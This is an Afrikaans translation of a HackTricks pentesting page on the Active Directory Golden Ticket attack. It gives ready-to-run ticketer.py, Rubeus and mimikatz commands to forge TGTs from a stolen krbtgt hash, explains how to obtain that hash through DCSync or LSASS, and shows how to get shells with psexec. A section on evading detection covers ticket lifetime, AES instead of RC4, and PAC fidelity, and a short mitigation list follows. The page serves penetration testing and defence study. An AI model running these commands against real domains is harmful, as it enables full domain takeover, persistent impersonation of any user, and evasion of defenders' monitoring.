# <span class="translation-source-anchor" id="golden-ticket"></span>Goue kaartjie

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="golden-ticket-1"></span>Goue kaartjie

’n **Goue-kaartjie** -aanval bestaan uit die **skepping van ’n geldige Ticket Granting Ticket (TGT) wat enige gebruiker naboots** deur die **NTLM-hash van die Active Directory (AD) krbtgt-rekening** te gebruik. Hierdie tegniek is besonder voordelig omdat dit **toegang tot enige diens of masjien** binne die domein as die nagebootste gebruiker moontlik maak. Dit is noodsaaklik om te onthou dat die **krbtgt-rekening se aanmeldbewyse nooit outomaties opgedateer word nie**.<sup>[[1]](#references)</sup>

Verskeie metodes kan gebruik word om die **NTLM-hash** van die krbtgt-rekening te verkry. Dit kan onttrek word uit die **Local Security Authority Subsystem Service (LSASS)-proses** of die **NT Directory Services (NTDS.dit)-lêer** wat op enige domeinbeheerder (DC) binne die domein geleë is. Daarbenewens is **die uitvoering van ’n DCsync-aanval** nog ’n strategie om hierdie NTLM-hash te verkry. Dit kan gedoen word met nutsmiddels soos die **lsadump::dcsync-module** in Mimikatz of die **secretsdump.py-skrip** van Impacket. Dit is belangrik om te beklemtoon dat **domeinadministrateurregte of ’n soortgelyke vlak van toegang gewoonlik nodig is** om hierdie handelinge uit te voer.<sup>[[2]](#references)</sup>

Hoewel die NTLM-hash hiervoor gebruik kan word, word dit om redes van operasionele sekuriteit **sterk aanbeveel** om **kaartjies met die Advanced Encryption Standard (AES) Kerberos-sleutels (AES128 en AES256) te vervals** . Dit is selfs belangriker in moderne domeine omdat **die gebruik van RC4 uitgefaseer word** en baie duideliker in Kerberos-telemetrie uitstaan.<sup>[[5]](#references)</sup>

```bash:From Linux
python ticketer.py -nthash 25b2076cda3bfd6209161a6c78a69c1c -domain-sid S-1-5-21-1339291983-1349129144-367733775 -domain jurassic.park stegosaurus
export KRB5CCNAME=/root/impacket-examples/stegosaurus.ccache
python psexec.py jurassic.park/stegosaurus@lab-wdc02.jurassic.park -k -no-pass
```

```bash:From Windows
# Rubeus
## The /ldap command will get the details from the LDAP (so you don't need to put the SID)
## The /printcmd option will print the complete command if later you want to generate a token offline
.\Rubeus.exe golden /rc4:<krbtgt_hash> /domain:<child_domain> /sid:<child_domain_sid> /sids:<parent_domain_sid>-519 /user:Administrator /ptt /ldap /nowrap /printcmd

# Example
.\Rubeus.exe golden /rc4:25b2076cda3bfd6209161a6c78a69c1c /domain:jurassic.park /sid:S-1-5-21-1339291983-1349129144-367733775 /user:stegosaurus /ptt /ldap /nowrap

#mimikatz
kerberos::golden /User:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /id:500 /groups:512 /startoffset:0 /endin:600 /renewmax:10080 /ptt
.\Rubeus.exe ptt /ticket:ticket.kirbi
klist #List tickets in memory

# Example using aes key
kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /aes256:430b2fdb13cc820d73ecf123dddd4c9d76425d4c2156b89ac551efb9d591a439 /ticket:golden.kirbi
```

### <span class="translation-source-anchor" id="modern-ticket-crafting-notes"></span>Notas oor die vervaardiging van moderne kaartjies

Wanneer moontlik, **raadpleeg eers LDAP en SYSVOL** en vervals dan die kaartjie met die werklike domeinbeleid en gebruiker se PAC-waardes, eerder as om dit handmatig uit te dink:<sup>[[4]](#references)</sup>

```bash
Rubeus.exe golden /aes256:<krbtgt_aes256> /user:<username> /ldap /printcmd /nowrap
```

- `/ldap` vra die DC vir die gebruiker-, groep-, NetBIOS- en beleidsdata wat gebruik word om ’n meer realistiese PAC saam te stel.
- `/printcmd` druk ’n vanlyn opdragreël af wat die verkreë PAC-velde bevat. Dit is nuttig as jy later dieselfde kaartjie wil vervals sonder om weer aan LDAP te raak.
- `/extendedupndns` voeg die nuwer `UpnDns`-PAC-elemente by wat die `samAccountName` en rekening-SID bevat.
- `/oldpac` verwyder die nuwer `Requestor`- en `Attributes`-PAC-buffers; dit is hoofsaaklik nuttig vir versoenbaarheidstoetse met ouer omgewings, nie vir die verstekpraktyk nie.

Van Linux af ondersteun onlangse weergawes van Impacket ook die byvoeging van die nuwer PAC-strukture en die instelling van ’n realistiese geldigheidstydperk:

```bash
python3 ticketer.py -aesKey <krbtgt_aes256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -user-id 500 -groups 512,513,518,519 -duration 10 \
  -extra-pac administrator
```

- `-duration` word in **ure** aangedui. Die verstekwaarde is **10 jaar**, wat opvallend is.
- `-extra-pac` voeg die nuwer `UPN_DNS`-PAC-inligting by.
- `-old-pac` dwing die ou PAC-uitleg af.
- `-extra-sid` is nuttig wanneer die PAC bykomende SID’s benodig (byvoorbeeld in eskalasiescenario’s van kind- na ouerdomein, wat in [SID-geskiedenis-inspuiting](sid-history-injection.md) behandel word).

**Sodra** jy die **goue kaartjie ingespuit het**, kan jy toegang tot die gedeelde lêers **(C$)** kry en dienste en WMI uitvoer. Jy kan dus **psexec** of **wmiexec** gebruik om ’n dop te kry (dit lyk nie of jy via winrm ’n dop kan kry nie).

### <span class="translation-source-anchor" id="bypassing-common-detections"></span>Omseiling van algemene opsporingsmeganismes

Die algemeenste maniere om ’n golden ticket op te spoor, is deur Kerberos-verkeer op die netwerk te **inspekteer** . Mimikatz **onderteken die TGT standaard vir 10 jaar**, wat as abnormaal sal uitstaan in daaropvolgende TGS-versoeke wat daarmee gemaak word.

`Lifetime : 3/11/2021 12:39:57 PM ; 3/9/2031 12:39:57 PM ; 3/9/2031 12:39:57 PM`

Gebruik die `/startoffset`-, `/endin`- en `/renewmax`-parameters om die beginverskuiwing, duur en maksimum aantal hernuwings (alles in minute) te beheer.

```
Get-DomainPolicy | select -expand KerberosPolicy
```

Ongelukkig word die TGT se leeftyd nie in 4769-gebeurtenisse aangeteken nie, dus sal jy hierdie inligting nie in die Windows-gebeurtenislogboeke vind nie. Wat jy egter kan korreleer, is **4769-gebeurtenisse sonder ’n voorafgaande 4768**. Dit is **nie moontlik om ’n TGS sonder ’n TGT aan te vra nie**, en as daar geen rekord is dat ’n TGT uitgereik is nie, kan ons aflei dat dit vanlyn vervals is.

In **nuwer Windows-bouweergawes** stel gebeurtenis-ID’s **4768** en **4769** ook heelwat beter **telemetrie oor enkripsietipes** beskikbaar. ’n Vervalste TGT/TGS wat **RC4 (`0x17`)** gebruik in ’n domein waar `krbtgt`, kliënte en dienste reeds AES-sleutels het, is baie makliker om raak te sien as ’n paar jaar gelede. Dit is nog ’n rede om **Golden Tickets wat deur AES beveilig word** te verkies en die domein se normale Kerberos-beleid so na as moontlik te volg.

Nog ’n OPSEC-kwessie is **PAC-getrouheid**. Kaartjies met onmoontlike groeplidmaatskappe, ontbrekende nuwer PAC-buffers, of rekeningmetadata wat nie met LDAP ooreenstem nie, is makliker om op te spoor wanneer verdedigers die PAC-inhoud teen AD-data valideer. As jy ’n TGT nodig het wat lyk asof dit werklik deur ’n DC uitgereik is, raadpleeg:

{{#ref}}
diamond-ticket.md
{{#endref}}

Daar is ook **omgewingsbeperkings** op volharding. Die `krbtgt`-rekening hou ’n **wagwoordgeskiedenis van 2**, dus kan ’n vervalste TGT geldig bly ná die **eerste** `krbtgt`-terugstelling as dit met die vorige sleutel onderteken is. Dit is waarom verdedigers Golden Tickets ongeldig maak deur **`krbtgt` twee keer terug te stel** en minstens die domein se maksimum kaartjieleeftyd tussen terugstellings te wag.<sup>[[3]](#references)</sup>

Om hierdie opsporingskontrole te **omseil** , kyk na die diamond tickets.

### <span class="translation-source-anchor" id="mitigation"></span>Versagting

- 4624: Rekeningaanmelding
- 4672: Administrateur-aanmelding
- `Get-WinEvent -FilterHashtable @{Logname='Security';ID=4672} -MaxEvents 1 | Format-List –Property`

Ander klein truuks wat verdedigers kan toepas, is om **waarskuwings te aktiveer vir 4769-gebeurtenisse vir sensitiewe gebruikers** , soos die verstekdomeinadministrateurrekening, en om waarskuwings te aktiveer vir **RC4-gebruik vir `krbtgt`** in domeine wat gewoonlik AES-kaartjies uitreik.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Kerberos (II): Hoe om Kerberos aan te val?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [Kerberos: Goue Kaartjies](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-golden-tickets)
- [3] [AD-forest-herstel - Stel die krbtgt-wagwoord terug | Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-the-krbtgt-password)
- [4] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [5] [Microsoft – Hoe om Kerberos KDC se gebruik van RC4 vir kaartjie-uitreiking aan diensrekeninge te bestuur (CVE-2026-20833)](https://support.microsoft.com/en-us/topic/how-to-manage-kerberos-kdc-usage-of-rc4-for-service-account-ticket-issuance-changes-related-to-cve-2026-20833-1ebcda33-720a-4da8-93c1-b0496e1910dc)

{{#include ../../banners/hacktricks-training.md}}
